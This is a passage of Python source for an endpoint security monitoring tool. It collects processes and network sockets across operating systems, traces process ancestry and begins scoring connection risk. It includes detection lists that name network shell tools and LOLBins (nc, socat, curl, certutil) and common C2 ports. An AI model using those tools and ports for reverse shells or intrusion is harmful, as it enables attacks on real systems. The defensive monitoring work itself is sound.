#!/usr/bin/env python3
"""HJ SOC Pulse — Standalone Cross-Platform Ephemeral SOC Endpoint TUI.

Author : Himanshu Sharma (HJ Nexus SOC & Pentest Studio)
Usage  : python3 -B hj_soc_pulse.py [--mode live|practice] [--install] [--self-test]
Works standalone on Linux, macOS, and Windows with Python 3.9+ (zero required deps).
"""

import sys

# Never write __pycache__/*.pyc files to disk
sys.dont_write_bytecode = True

import argparse
import atexit
from collections import OrderedDict
import ctypes
from dataclasses import dataclass, field
import hashlib
import ipaddress
import json
import os
import platform
import re
import secrets
import shutil
import signal
import socket as pysock
import sqlite3
import struct
import subprocess
import tempfile
import textwrap
import threading
import time
from typing import Callable, Dict, Iterable, List, Optional, Set, Tuple

__app_name__ = "HJ SOC Pulse"
__brand__ = "HJ Nexus SOC & Pentest Studio"
__author__ = "Himanshu Sharma"
__version__ = "1.0.0"

DEFAULT_PRACTICE_DB = "practice_soc.db"
MAX_CHAIN_DEPTH = 12
VIEW_PRESETS = ("all", "alerts", "listeners", "external", "delta")


# ============================================================================
# 1. SYSTEM THEME DETECTION & DUAL CALIBRATED PALETTES
# ============================================================================


def detect_system_theme() -> str:
    """Detect whether the host OS is currently in 'dark' or 'light' mode."""
    system = platform.system()

    if system == "Darwin":
        try:
            proc = subprocess.run(
                ["defaults", "read", "-g", "AppleInterfaceStyle"],
                capture_output=True,
                text=True,
                timeout=0.6,
                check=False,
            )
            if proc.returncode == 0 and "dark" in proc.stdout.strip().lower():
                return "dark"
            return "light"
        except Exception:
            pass

    elif system == "Windows":
        try:
            import winreg  # type: ignore

            key_path = r"Software\Microsoft\Windows\CurrentVersion\Themes\Personalize"
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path) as key:
                val, _ = winreg.QueryValueEx(key, "AppsUseLightTheme")
                return "light" if int(val) == 1 else "dark"
        except Exception:
            pass

    else:
        try:
            proc = subprocess.run(
                ["gsettings", "get", "org.gnome.desktop.interface", "color-scheme"],
                capture_output=True,
                text=True,
                timeout=0.6,
                check=False,
            )
            out = proc.stdout.strip().lower()
            if "prefer-dark" in out:
                return "dark"
            if "prefer-light" in out or "default" in out:
                gtk = subprocess.run(
                    ["gsettings", "get", "org.gnome.desktop.interface", "gtk-theme"],
                    capture_output=True,
                    text=True,
                    timeout=0.6,
                    check=False,
                )
                if "dark" in gtk.stdout.lower():
                    return "dark"
                if "prefer-light" in out:
                    return "light"
        except Exception:
            pass

        gtk_env = os.environ.get("GTK_THEME", "").lower()
        if "dark" in gtk_env:
            return "dark"
        if "light" in gtk_env:
            return "light"

    colorfgbg = os.environ.get("COLORFGBG", "")
    if ";" in colorfgbg:
        try:
            bg = int(colorfgbg.split(";")[-1])
            return "light" if bg >= 7 else "dark"
        except ValueError:
            pass

    return "dark"


@dataclass(frozen=True)
class ThemePalette:
    name: str
    reset: str
    bg: str
    panel_bg: str
    header_bg: str
    fg: str
    muted: str
    faint: str
    border: str
    accent: str
    accent_bold: str
    badge_bg: str
    badge_fg: str
    selected_bg: str
    selected_fg: str
    crit: str
    high: str
    med: str
    low: str
    ok: str
    tag_new: str
    tag_blk: str
    tag_warn: str
    footer_bg: str


DARK_PALETTE = ThemePalette(
    name="DARK",
    reset="\x1b[0m",
    bg="\x1b[48;5;234m",
    panel_bg="\x1b[48;5;235m",
    header_bg="\x1b[48;5;236m",
    fg="\x1b[38;5;252m",
    muted="\x1b[38;5;245m",
    faint="\x1b[38;5;239m",
    border="\x1b[38;5;240m",
    accent="\x1b[38;5;39m",
    accent_bold="\x1b[1;38;5;39m",
    badge_bg="\x1b[48;5;39m",
    badge_fg="\x1b[1;38;5;232m",
    selected_bg="\x1b[48;5;24m",
    selected_fg="\x1b[1;38;5;255m",
    crit="\x1b[1;38;5;196m",
    high="\x1b[1;38;5;208m",
    med="\x1b[1;38;5;220m",
    low="\x1b[38;5;78m",
    ok="\x1b[38;5;42m",
    tag_new="\x1b[1;38;5;51m",
    tag_blk="\x1b[1;38;5;203m",
    tag_warn="\x1b[38;5;214m",
    footer_bg="\x1b[48;5;236m",
)

LIGHT_PALETTE = ThemePalette(
    name="LIGHT",
    reset="\x1b[0m",
    bg="\x1b[48;5;255m",
    panel_bg="\x1b[48;5;254m",
    header_bg="\x1b[48;5;252m",
    fg="\x1b[38;5;235m",
    muted="\x1b[38;5;243m",
    faint="\x1b[38;5;250m",
    border="\x1b[38;5;246m",
    accent="\x1b[38;5;25m",
    accent_bold="\x1b[1;38;5;25m",
    badge_bg="\x1b[48;5;25m",
    badge_fg="\x1b[1;38;5;255m",
    selected_bg="\x1b[48;5;153m",
    selected_fg="\x1b[1;38;5;232m",
    crit="\x1b[1;38;5;160m",
    high="\x1b[1;38;5;166m",
    med="\x1b[1;38;5;136m",
    low="\x1b[38;5;28m",
    ok="\x1b[38;5;29m",
    tag_new="\x1b[1;38;5;26m",
    tag_blk="\x1b[1;38;5;160m",
    tag_warn="\x1b[38;5;130m",
    footer_bg="\x1b[48;5;252m",
)

PALETTES: Dict[str, ThemePalette] = {"dark": DARK_PALETTE, "light": LIGHT_PALETTE}


class ThemeManager:
    """Tracks OS System Theme and provides the active Dual Dark/Light palette."""

    def __init__(self, mode: str = "system") -> None:
        normalized = (mode or "system").strip().lower()
        if normalized not in ("system", "dark", "light"):
            normalized = "system"
        self.mode = normalized
        self._resolved = detect_system_theme() if self.mode == "system" else self.mode

    def refresh_system_theme(self) -> None:
        if self.mode == "system":
            self._resolved = detect_system_theme()

    def toggle(self) -> str:
        self._resolved = "light" if self._resolved == "dark" else "dark"
        self.mode = self._resolved
        return self._resolved

    def sync_to_system(self) -> str:
        self.mode = "system"
        self._resolved = detect_system_theme()
        return self._resolved

    @property
    def label(self) -> str:
        suffix = "(SYS)" if self.mode == "system" else "(MAN)"
        return f"{self._resolved.upper()} {suffix}"

    @property
    def palette(self) -> ThemePalette:
        return PALETTES[self._resolved]


# ============================================================================
# 2. DATA MODELS
# ============================================================================


@dataclass
class ProcessInfo:
    pid: int
    ppid: int
    name: str
    exe: str = ""
    cmdline: str = ""
    username: str = ""


@dataclass
class SocketRecord:
    pid: int
    proto: str
    family: str
    local_ip: str
    local_port: int
    remote_ip: str
    remote_port: int
    status: str
    scenario_tag: str = ""
    scenario_note: str = ""

    @property
    def key(self) -> Tuple[int, str, str, str, int, str, int, str]:
        return (
            self.pid,
            self.proto,
            self.family,
            self.local_ip,
            self.local_port,
            self.remote_ip,
            self.remote_port,
            self.status,
        )

    @property
    def local_endpoint(self) -> str:
        if ":" in self.local_ip and not self.local_ip.startswith("["):
            return f"[{self.local_ip}]:{self.local_port}"
        return f"{self.local_ip}:{self.local_port}"

    @property
    def remote_endpoint(self) -> str:
        if (not self.remote_ip or self.remote_ip in ("*", "0.0.0.0", "::")) and self.remote_port == 0:
            return "*:*"
        if ":" in self.remote_ip and not self.remote_ip.startswith("["):
            return f"[{self.remote_ip}]:{self.remote_port}"
        return f"{self.remote_ip}:{self.remote_port}"


@dataclass
class CollectorSnapshot:
    processes: Dict[int, ProcessInfo]
    sockets: List[SocketRecord]
    coverage: str
    coverage_reason: str
    backend: str
    timestamp: float


@dataclass
class RiskAssessment:
    score: int
    level: str
    reasons: List[str] = field(default_factory=list)
    mitre_tags: List[str] = field(default_factory=list)
    local_cidr_class: str = "UNKNOWN"
    remote_cidr_class: str = "NONE"
    advisory_notes: List[str] = field(default_factory=list)


@dataclass
class EnrichmentInfo:
    exe_path: str
    sha256: str
    sig_status: str
    sig_detail: str
    redacted_cmdline: str
    cached: bool = False


@dataclass
class ConnectionRow:
    socket: SocketRecord
    process: ProcessInfo
    ancestry: List[ProcessInfo]
    chain_truncated: bool
    chain_cycle_detected: bool
    chain_preview: str
    risk: RiskAssessment
    is_new: bool = False
    is_blocked: bool = False
    tags: List[str] = field(default_factory=list)


@dataclass
class DiffResult:
    new_keys: set
    closed_keys: set
    new_count: int
    closed_count: int
    total_count: int


@dataclass
class FirewallRule:
    rule_id: str
    target_ip: str
    target_port: int
    proto: str
    os_name: str
    backend: str
    preview_cmd: str
    rollback_cmd: str
    applied: bool = False
    dry_run: bool = True
    note: str = ""


# ============================================================================
# 3. EPHEMERAL WORKSPACE & SIGNAL-SAFE CLEANUP
# ============================================================================


class EphemeralWorkspace:
    """Manages run-scoped temporary storage and guaranteed teardown on exit."""

    def __init__(self, keep_blocks: bool = False) -> None:
        self.run_id = f"HJ-{secrets.token_hex(3).upper()}"
        self.keep_blocks = keep_blocks
        self._lock = threading.Lock()
        self._cleaned = False
        self._callbacks: List[Callable[[], None]] = []
        self._win_ctrl_handler = None
        self.run_dir: Optional[str] = None
        self._create_run_dir()

    def _create_run_dir(self) -> None:
        base_dir: Optional[str] = None
        if platform.system() == "Linux" and os.path.isdir("/dev/shm") and os.access("/dev/shm", os.W_OK):
            base_dir = "/dev/shm"

        prefix = f"hj_soc_pulse_{self.run_id}_"
        self.run_dir = tempfile.mkdtemp(prefix=prefix, dir=base_dir)
        if os.name == "posix":
            try:
                os.chmod(self.run_dir, 0o700)
            except OSError:
                pass

    def temp_path(self, filename: str) -> str:
        if not self.run_dir or not os.path.isdir(self.run_dir):
            self._create_run_dir()
        assert self.run_dir is not None
        return os.path.join(self.run_dir, os.path.basename(filename))

    def register_cleanup(self, fn: Callable[[], None]) -> None:
        with self._lock:
            self._callbacks.append(fn)

    def install_handlers(self) -> None:
        atexit.register(self.cleanup)
        for name in ("SIGINT", "SIGTERM", "SIGHUP", "SIGBREAK"):
            sig = getattr(signal, name, None)
            if sig is None:
                continue
            try:
                signal.signal(sig, self._signal_handler)
            except (ValueError, OSError):
                pass
        if platform.system() == "Windows":
            self._install_windows_close_handler()

    def _install_windows_close_handler(self) -> None:
        try:
            handler_type = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_uint)  # type: ignore[attr-defined]

            def _ctrl_callback(_ctrl_type: int) -> bool:
                self.cleanup()
                return False

            self._win_ctrl_handler = handler_type(_ctrl_callback)
            ctypes.windll.kernel32.SetConsoleCtrlHandler(self._win_ctrl_handler, True)  # type: ignore[attr-defined]
        except Exception:
            pass

    def _signal_handler(self, signum: int, _frame) -> None:
        self.cleanup()
        try:
            sys.stdout.write("\x1b[?1000l\x1b[?1006l\x1b[?25h\x1b[?1049l\x1b[0m")
            sys.stdout.flush()
        except Exception:
            pass
        raise SystemExit(128 + signum)

    def cleanup(self) -> bool:
        with self._lock:
            if self._cleaned:
                return False
            self._cleaned = True
            callbacks = list(reversed(self._callbacks))
            self._callbacks.clear()
            run_dir = self.run_dir
            self.run_dir = None

        for cb in callbacks:
            try:
                cb()
            except Exception:
                pass

        if run_dir and os.path.exists(run_dir):
            shutil.rmtree(run_dir, ignore_errors=True)
        return True


# ============================================================================
# 4. CROSS-PLATFORM COLLECTOR (psutil + zero-dep native OS fallbacks)
# ============================================================================


def detect_privilege_coverage() -> Tuple[str, str]:
    sys_name = platform.system()
    if sys_name == "Windows":
        try:
            is_admin = bool(ctypes.windll.shell32.IsUserAnAdmin())  # type: ignore[attr-defined]
        except Exception:
            is_admin = False
        if is_admin:
            return "FULL", "Administrator token active; system-wide sockets & processes visible."
        return "PARTIAL", "Standard user token; elevated processes/sockets omitted (run as Admin for FULL)."

    euid = os.geteuid() if hasattr(os, "geteuid") else 1000
    if euid == 0:
        return "FULL", "Root (euid=0) active; all OS processes, FDs & sockets visible."
    user = os.environ.get("USER") or os.environ.get("LOGNAME") or f"uid={euid}"
    return "PARTIAL", f"Unprivileged user ({user}); root/other-user FDs & paths omitted (sudo for FULL)."


def _split_host_port(endpoint: str) -> Tuple[str, int]:
    ep = endpoint.strip()
    if not ep or ep in ("*:*", "*"):
        return "*", 0
    if ep.startswith("["):
        match = re.match(r"^\[([^\]]+)\]:(\d+|\*)$", ep)
        if match:
            host = match.group(1)
            port = 0 if match.group(2) == "*" else int(match.group(2))
            return host, port
    if ":" in ep:
        host, port_str = ep.rsplit(":", 1)
        port = 0 if port_str in ("*", "") else int(port_str)
        return host, port
    return ep, 0


def _collect_psutil() -> Tuple[Dict[int, ProcessInfo], List[SocketRecord]]:
    import psutil  # type: ignore

    procs: Dict[int, ProcessInfo] = {}
    for p in psutil.process_iter(["pid", "ppid", "name", "exe", "cmdline", "username"]):
        try:
            info = p.info
            pid = int(info["pid"])
            ppid = int(info.get("ppid") or 0)
            name = info.get("name") or f"pid-{pid}"
            exe = info.get("exe") or ""
            cmd_list = info.get("cmdline") or []
            cmdline = " ".join(cmd_list) if isinstance(cmd_list, list) else str(cmd_list)
            user = info.get("username") or ""
            procs[pid] = ProcessInfo(pid=pid, ppid=ppid, name=name, exe=exe, cmdline=cmdline or exe or name, username=user)
        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
            continue

    sockets: List[SocketRecord] = []
    try:
        conns = psutil.net_connections(kind="inet")
    except (psutil.AccessDenied, PermissionError):
        conns = []
        for p in psutil.process_iter(["pid"]):
            try:
                conns.extend(p.net_connections(kind="inet"))
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                continue

    for c in conns:
        pid = int(c.pid or 0)
        proto = "TCP" if c.type == pysock.SOCK_STREAM else "UDP"
        family = "IPv6" if c.family == pysock.AF_INET6 else "IPv4"
        lip = c.laddr.ip if c.laddr else "0.0.0.0"
        lport = int(c.laddr.port) if c.laddr else 0
        rip = c.raddr.ip if c.raddr else "*"
        rport = int(c.raddr.port) if c.raddr else 0
        status = c.status or ("STATELESS" if proto == "UDP" else "UNKNOWN")
        sockets.append(SocketRecord(pid=pid, proto=proto, family=family, local_ip=lip, local_port=lport, remote_ip=rip, remote_port=rport, status=status))
    return procs, sockets


def _collect_macos_native() -> Tuple[Dict[int, ProcessInfo], List[SocketRecord]]:
    procs: Dict[int, ProcessInfo] = {}
    ps_comm = subprocess.run(["ps", "-axo", "pid=,ppid=,user=,comm="], capture_output=True, text=True, timeout=3.0, check=False)
    for line in ps_comm.stdout.splitlines():
        parts = line.strip().split(None, 3)
        if len(parts) < 4:
            continue
        try:
            pid, ppid = int(parts[0]), int(parts[1])
        except ValueError:
            continue
        exe = parts[3].strip()
        procs[pid] = ProcessInfo(pid=pid, ppid=ppid, name=os.path.basename(exe) or exe, exe=exe, cmdline=exe, username=parts[2])

    ps_args = subprocess.run(["ps", "-axo", "pid=,args="], capture_output=True, text=True, timeout=3.0, check=False)
    for line in ps_args.stdout.splitlines():
        parts = line.strip().split(None, 1)
        if len(parts) == 2:
            try:
                pid = int(parts[0])
            except ValueError:
                continue
            if pid in procs:
                procs[pid].cmdline = parts[1].strip()

    lsof = subprocess.run(["lsof", "-i", "-n", "-P", "-F", "pcnPtT"], capture_output=True, text=True, timeout=4.0, check=False)
    sockets: List[SocketRecord] = []
    cur_pid, cur_comm, cur_fd_open, cur_family, cur_proto, cur_name, cur_state = 0, "", False, "IPv4", "TCP", "", ""

    def flush_record() -> None:
        nonlocal cur_fd_open, cur_name, cur_state
        if not cur_fd_open or not cur_name:
            cur_fd_open = False
            cur_name = ""
            cur_state = ""
            return
        if "->" in cur_name:
            local_ep, remote_ep = cur_name.split("->", 1)
            lip, lport = _split_host_port(local_ep)
            rip, rport = _split_host_port(remote_ep)
            default_status = "ESTABLISHED" if cur_proto == "TCP" else "CONNECTED"
        else:
            lip, lport = _split_host_port(cur_name)
            rip, rport = "*", 0
            default_status = "LISTEN" if cur_proto == "TCP" else "STATELESS"

        if cur_pid and cur_pid not in procs:
            procs[cur_pid] = ProcessInfo(pid=cur_pid, ppid=0, name=cur_comm or f"pid-{cur_pid}", cmdline=cur_comm)
        sockets.append(SocketRecord(pid=cur_pid, proto=cur_proto, family=cur_family, local_ip=lip, local_port=lport, remote_ip=rip, remote_port=rport, status=cur_state or default_status))
        cur_fd_open = False
        cur_name = ""
        cur_state = ""

    for raw_line in lsof.stdout.splitlines():
        if not raw_line:
            continue
        tag, val = raw_line[0], raw_line[1:]
        if tag == "p":
            flush_record()
            try:
                cur_pid = int(val)
            except ValueError:
                cur_pid = 0
            cur_comm = ""
        elif tag == "c":
            cur_comm = val
        elif tag == "f":
            flush_record()
            cur_fd_open, cur_family, cur_proto = True, "IPv4", "TCP"
        elif tag == "t" and val in ("IPv4", "IPv6"):
            cur_family = val
        elif tag == "P" and val in ("TCP", "UDP"):
            cur_proto = val
        elif tag == "n":
            cur_name = val
        elif tag == "T" and val.startswith("ST="):
            cur_state = val[3:]

    flush_record()
    return procs, sockets


def _decode_proc_hex_addr(hex_ip_port: str, ipv6: bool = False) -> Tuple[str, int]:
    ip_hex, port_hex = hex_ip_port.split(":")
    port = int(port_hex, 16)
    raw = bytes.fromhex(ip_hex)
    if not ipv6:
        ip = pysock.inet_ntop(pysock.AF_INET, raw[::-1] if struct.pack("=I", 1) == struct.pack("<I", 1) else raw)
        return ip, port
    words = [raw[i : i + 4][::-1] for i in range(0, 16, 4)]
    return pysock.inet_ntop(pysock.AF_INET6, b"".join(words)), port


_LINUX_TCP_STATES = {
    "01": "ESTABLISHED", "02": "SYN_SENT", "03": "SYN_RECV", "04": "FIN_WAIT1",
    "05": "FIN_WAIT2", "06": "TIME_WAIT", "07": "CLOSE", "08": "CLOSE_WAIT",
    "09": "LAST_ACK", "0A": "LISTEN", "0B": "CLOSING",
}


def _collect_linux_native() -> Tuple[Dict[int, ProcessInfo], List[SocketRecord]]:
    procs: Dict[int, ProcessInfo] = {}
    inode_to_pid: Dict[str, int] = {}

    for entry in os.listdir("/proc"):
        if not entry.isdigit():
            continue
        pid = int(entry)
        pdir = os.path.join("/proc", entry)
        try:
            with open(os.path.join(pdir, "stat"), "r", encoding="utf-8", errors="replace") as f:
                st_txt = f.read()
            rp = st_txt.rfind(")")
            comm = st_txt[st_txt.find("(") + 1 : rp]
            rest = st_txt[rp + 2 :].split()
            ppid = int(rest[1]) if len(rest) > 1 else 0
        except Exception:
            continue

        exe, cmdline, user = "", "", ""
        try:
            exe = os.readlink(os.path.join(pdir, "exe"))
        except Exception:
            pass
        try:
            with open(os.path.join(pdir, "cmdline"), "rb") as f:
                cmdline = f.read().replace(b"\x00", b" ").decode("utf-8", errors="replace").strip()
        except Exception:
            pass
        try:
            with open(os.path.join(pdir, "status"), "r", encoding="utf-8", errors="replace") as f:
                for sl in f:
                    if sl.startswith("Uid:"):
                        uid = sl.split()[1]
                        try:
                            import pwd  # type: ignore

                            user = pwd.getpwuid(int(uid)).pw_name
                        except Exception:
                            user = uid
                        break
        except Exception:
            pass

        procs[pid] = ProcessInfo(pid=pid, ppid=ppid, name=comm, exe=exe, cmdline=cmdline or exe or comm, username=user)
        try:
            for fd in os.listdir(os.path.join(pdir, "fd")):
                try:
                    t = os.readlink(os.path.join(pdir, "fd", fd))
                    if t.startswith("socket:[") and t.endswith("]"):
                        inode_to_pid[t[8:-1]] = pid
                except Exception:
                    continue
        except Exception:
            pass

    sockets: List[SocketRecord] = []
    for path, proto, family, is_v6 in (
        ("/proc/net/tcp", "TCP", "IPv4", False),
        ("/proc/net/tcp6", "TCP", "IPv6", True),
        ("/proc/net/udp", "UDP", "IPv4", False),
        ("/proc/net/udp6", "UDP", "IPv6", True),
    ):
        if not os.path.exists(path):
            continue
        try:
            with open(path, "r", encoding="utf-8", errors="replace") as f:
                lines = f.readlines()[1:]
        except Exception:
            continue
        for line in lines:
            cols = line.split()
            if len(cols) < 10:
                continue
            lip, lport = _decode_proc_hex_addr(cols[1], ipv6=is_v6)
            rip, rport = _decode_proc_hex_addr(cols[2], ipv6=is_v6)
            status = _LINUX_TCP_STATES.get(cols[3].upper(), "STATELESS" if proto == "UDP" else cols[3].upper())
            if rport == 0 and rip in ("0.0.0.0", "::"):
                rip = "*"
            pid = inode_to_pid.get(cols[9], 0)
            if pid == 0 and 0 not in procs:
                procs[0] = ProcessInfo(pid=0, ppid=0, name="kernel/unowned")
            sockets.append(SocketRecord(pid=pid, proto=proto, family=family, local_ip=lip, local_port=lport, remote_ip=rip, remote_port=rport, status=status))
    return procs, sockets


def _collect_windows_native() -> Tuple[Dict[int, ProcessInfo], List[SocketRecord]]:
    procs: Dict[int, ProcessInfo] = {}
    ps_cmd = "Get-CimInstance Win32_Process | Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine | ConvertTo-Json -Compress"
    try:
        proc = subprocess.run(["powershell", "-NoProfile", "-Command", ps_cmd], capture_output=True, text=True, timeout=5.0, check=False)
        if proc.returncode == 0 and proc.stdout.strip():
            data = json.loads(proc.stdout)
            if isinstance(data, dict):
                data = [data]
            for item in data:
                pid = int(item.get("ProcessId") or 0)
                ppid = int(item.get("ParentProcessId") or 0)
                name = item.get("Name") or f"pid-{pid}"
                exe = item.get("ExecutablePath") or ""
                procs[pid] = ProcessInfo(pid=pid, ppid=ppid, name=name, exe=exe, cmdline=item.get("CommandLine") or exe or name)
    except Exception:
        pass

    sockets: List[SocketRecord] = []
    ns = subprocess.run(["netstat", "-ano"], capture_output=True, text=True, timeout=4.0, check=False)
    for line in ns.stdout.splitlines():
        cols = line.strip().split()
        if len(cols) < 4:
            continue
        proto = cols[0].upper()
        if proto not in ("TCP", "UDP"):
            continue
        lip, lport = _split_host_port(cols[1])
        rip, rport = _split_host_port(cols[2])
        family = "IPv6" if ":" in lip else "IPv4"
        status = cols[3].upper() if proto == "TCP" and len(cols) >= 5 else "STATELESS"
        try:
            pid = int(cols[4] if proto == "TCP" and len(cols) >= 5 else cols[-1])
        except ValueError:
            pid = 0
        if pid not in procs:
            procs[pid] = ProcessInfo(pid=pid, ppid=0, name=f"pid-{pid}")
        sockets.append(SocketRecord(pid=pid, proto=proto, family=family, local_ip=lip, local_port=lport, remote_ip=rip, remote_port=rport, status=status))
    return procs, sockets


def collect_live_snapshot() -> CollectorSnapshot:
    coverage, reason = detect_privilege_coverage()
    sys_name = platform.system()
    try:
        import psutil  # type: ignore  # noqa: F401

        procs, sockets = _collect_psutil()
        backend = "psutil"
    except ImportError:
        if sys_name == "Darwin":
            procs, sockets = _collect_macos_native()
            backend = "native-macos (lsof+ps)"
        elif sys_name == "Linux":
            procs, sockets = _collect_linux_native()
            backend = "native-linux (/proc)"
        elif sys_name == "Windows":
            procs, sockets = _collect_windows_native()
            backend = "native-windows (netstat+cim)"
        else:
            procs, sockets = {}, []
            backend = f"unsupported ({sys_name})"

    return CollectorSnapshot(processes=procs, sockets=sockets, coverage=coverage, coverage_reason=reason, backend=backend, timestamp=time.time())


# ============================================================================
# 5. CYCLE-SAFE CHAIN BUILDER & DIFF ENGINE
# ============================================================================


def build_process_chain(pid: int, processes: Dict[int, ProcessInfo], max_depth: int = MAX_CHAIN_DEPTH) -> Tuple[List[ProcessInfo], bool, bool]:
    visited = set()
    chain_leaf_to_root: List[ProcessInfo] = []
    truncated = False
    cycle_detected = False
    cur_pid = pid

    for _ in range(max_depth):
        if cur_pid in visited:
            cycle_detected = True
            break
        visited.add(cur_pid)
        proc = processes.get(cur_pid)
        if proc is None:
            chain_leaf_to_root.append(ProcessInfo(pid=cur_pid, ppid=0, name="kernel" if cur_pid == 0 else f"pid-{cur_pid}"))
            break
        chain_leaf_to_root.append(proc)
        if proc.ppid == cur_pid or proc.ppid in visited:
            cycle_detected = True
            break
        if proc.ppid <= 0 or cur_pid == 1:
            break
        cur_pid = proc.ppid
    else:
        truncated = True

    chain_leaf_to_root.reverse()
    return chain_leaf_to_root, truncated, cycle_detected


def format_chain_preview(ancestry: List[ProcessInfo], sock: SocketRecord, truncated: bool = False) -> str:
    prefix = "... -> " if truncated else ""
    nodes = [f"{p.name}({p.pid})" for p in ancestry[-3:]]
    target = sock.remote_endpoint if sock.remote_endpoint != "*:*" else f"*:{sock.local_port}"
    return f"{prefix}{' -> '.join(nodes)} -> {target}"


SocketKey = Tuple[int, str, str, str, int, str, int, str]


class DiffEngine:
    """Computes +NEW and -CLOSED transitions BEFORE overwriting prev_keys."""

    def __init__(self) -> None:
        self._prev_keys: Set[SocketKey] = set()
        self._initialized = False

    def reset(self) -> None:
        self._prev_keys.clear()
        self._initialized = False

    def compute(self, current_keys: Iterable[SocketKey]) -> DiffResult:
        curr_set = set(current_keys)
        if not self._initialized:
            self._prev_keys = curr_set
            self._initialized = True
            return DiffResult(set(), set(), 0, 0, len(curr_set))
        new_keys = curr_set - self._prev_keys
        closed_keys = self._prev_keys - curr_set
        self._prev_keys = curr_set
        return DiffResult(new_keys, closed_keys, len(new_keys), len(closed_keys), len(curr_set))


# ============================================================================
# 6. RISK SCORER, CIDR CLASSIFICATION & OFFLINE SECURITY CONTEXT
# ============================================================================

TEMP_EXEC_MARKERS = ("/tmp/", "/var/tmp/", "/dev/shm/", "\\appdata\\local\\temp\\", "\\windows\\temp\\", "/private/tmp/", "/downloads/", "\\downloads\\")
SHELL_OR_LOLBIN_NAMES = {"sh", "bash", "zsh", "dash", "ksh", "nc", "ncat", "netcat", "socat", "curl", "wget", "powershell", "powershell.exe", "pwsh", "cmd.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe", "osascript"}
SUSPICIOUS_PARENT_TRIGGERS = {"winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "acrobat.exe", "preview", "microsoft word", "microsoft excel", "wps", "soffice.bin"}
C2_COMMON_PORTS = {4444, 1337, 31337, 5555, 6666, 6667, 7777, 9001, 12345}
EXPOSED_SENSITIVE_PORTS = {22: "SSH", 23: "Telnet", 445: "SMB", 2375: "Docker Unencrypted API", 3389: "RDP", 5005: "Java JDWP Debugger", 5678: "Python debugpy", 5900: "VNC", 6379: "Redis", 9222: "Chrome DevTools", 9229: "Node.js Inspector", 27017: "MongoDB"}
WELL_KNOWN_SERVICES = {21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS", 80: "HTTP", 123: "NTP", 443: "HTTPS/TLS", 445: "SMB", 993: "IMAPS", 1337: "Alt-C2/Dev", 3000: "Dev-HTTP", 3306: "MySQL", 3389: "RDP", 4444: "C2/Metasploit-Default", 5000: "AirPlay/Dev-HTTP", 5353: "mDNS", 5432: "PostgreSQL", 5555: "ADB/C2", 5678: "debugpy", 6379: "Redis", 7000: "AirPlay/Control", 8000: "Alt-HTTP", 8080: "HTTP-Proxy/Alt", 8443: "Alt-HTTPS", 9001: "Tor/C2", 9229: "Node-Inspector", 27017: "MongoDB"}


def identify_service(port: int, proto: str = "TCP") -> str:
    if port <= 0:
        return "ephemeral/wildcard"
    if port in WELL_KNOWN_SERVICES:
        return WELL_KNOWN_SERVICES[port]
    try:
        return pysock.getservbyport(port, proto.lower())
    except OSError:
        return f"port-{port}"


def classify_ip(ip_str: str) -> str:
    cleaned = (ip_str or "").strip()
    if not cleaned or cleaned == "*":
        return "NONE"
    if "%" in cleaned:
        cleaned = cleaned.split("%", 1)[0]
    try:
        addr = ipaddress.ip_address(cleaned)
    except ValueError:
        return "UNKNOWN"
    if addr.is_unspecified:
        return "UNSPECIFIED"
    if addr.is_loopback:
        return "LOOPBACK"
    if addr.is_link_local:
        return "LINK-LOCAL"
    if addr.is_multicast:
        return "MULTICAST"
    if addr.version == 4 and addr in ipaddress.IPv4Network("100.64.0.0/10"):
        return "CGNAT"
    if addr.is_private:
        return "RFC1918"
    if addr.is_reserved:
        return "RESERVED"
    return "PUBLIC"


@dataclass
class OfflineIntelContext:
    ioc_ips: Dict[str, str] = field(default_factory=dict)
    ioc_cidrs: List[Tuple[ipaddress._BaseNetwork, str]] = field(default_factory=list)
    allowlist_procs: Set[str] = field(default_factory=set)
    allowlist_cidrs: List[ipaddress._BaseNetwork] = field(default_factory=list)
    custom_rules: List[Dict[str, object]] = field(default_factory=list)
    source_label: str = "built-in-offline"

    @classmethod
    def from_json_file(cls, path: str) -> "OfflineIntelContext":
        ctx = cls(source_label=os.path.basename(path))
        if not path or not os.path.exists(path):
            return ctx
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
        for ip_str, label in (data.get("ioc_ips") or {}).items():
            ctx.ioc_ips[str(ip_str).strip()] = str(label)
        for entry in data.get("ioc_cidrs") or []:
            cidr = str(entry.get("cidr", "")).strip()
            label = str(entry.get("label", "Offline CIDR Indicator"))
            try:
                ctx.ioc_cidrs.append((ipaddress.ip_network(cidr, strict=False), label))
            except ValueError:
                continue
        for p in data.get("allowlist_processes") or []:
            ctx.allowlist_procs.add(str(p).lower())
        for c in data.get("allowlist_cidrs") or []:
            try:
                ctx.allowlist_cidrs.append(ipaddress.ip_network(str(c), strict=False))
            except ValueError:
                continue
        ctx.custom_rules = list(data.get("detection_rules") or [])
        return ctx

    def match_remote_ip(self, ip_str: str) -> Optional[str]:
        cleaned = (ip_str or "").split("%", 1)[0].strip()
        if not cleaned or cleaned == "*":
            return None
        if cleaned in self.ioc_ips:
            return self.ioc_ips[cleaned]
        try:
            addr = ipaddress.ip_address(cleaned)
        except ValueError:
            return None
        for net, label in self.ioc_cidrs:
            if addr.version == net.version and addr in net:
                return f"{label} ({net})"
        return None

    def is_allowlisted_ip(self, ip_str: str) -> bool:
        cleaned = (ip_str or "").split("%", 1)[0].strip()
        try:
            addr = ipaddress.ip_address(cleaned)
        except ValueError:
            return False
        return any(addr.version == net.version and addr in net for net in self.allowlist_cidrs)


def score_connection(sock: SocketRecord, proc: ProcessInfo, ancestry: List[ProcessInfo], intel: Optional[OfflineIntelContext] = None) -> RiskAssessment:
    score, reasons, mitre, advisory = 0, [], [], []
    local_cls, remote_cls = classify_ip(sock.local_ip), classify_ip(sock.remote_ip)
    pname, exe_lower, cmd_lower = (proc.name or "").lower(), (proc.exe or "").lower(), (proc.cmdline or "").lower()

    if any(m in exe_lower or m in cmd_lower for m in TEMP_EXEC_MARKERS):
        score += 35
        reasons.append("+35 Binary/script executing from temporary or Downloads directory")
        mitre.append("T1059/T1204")
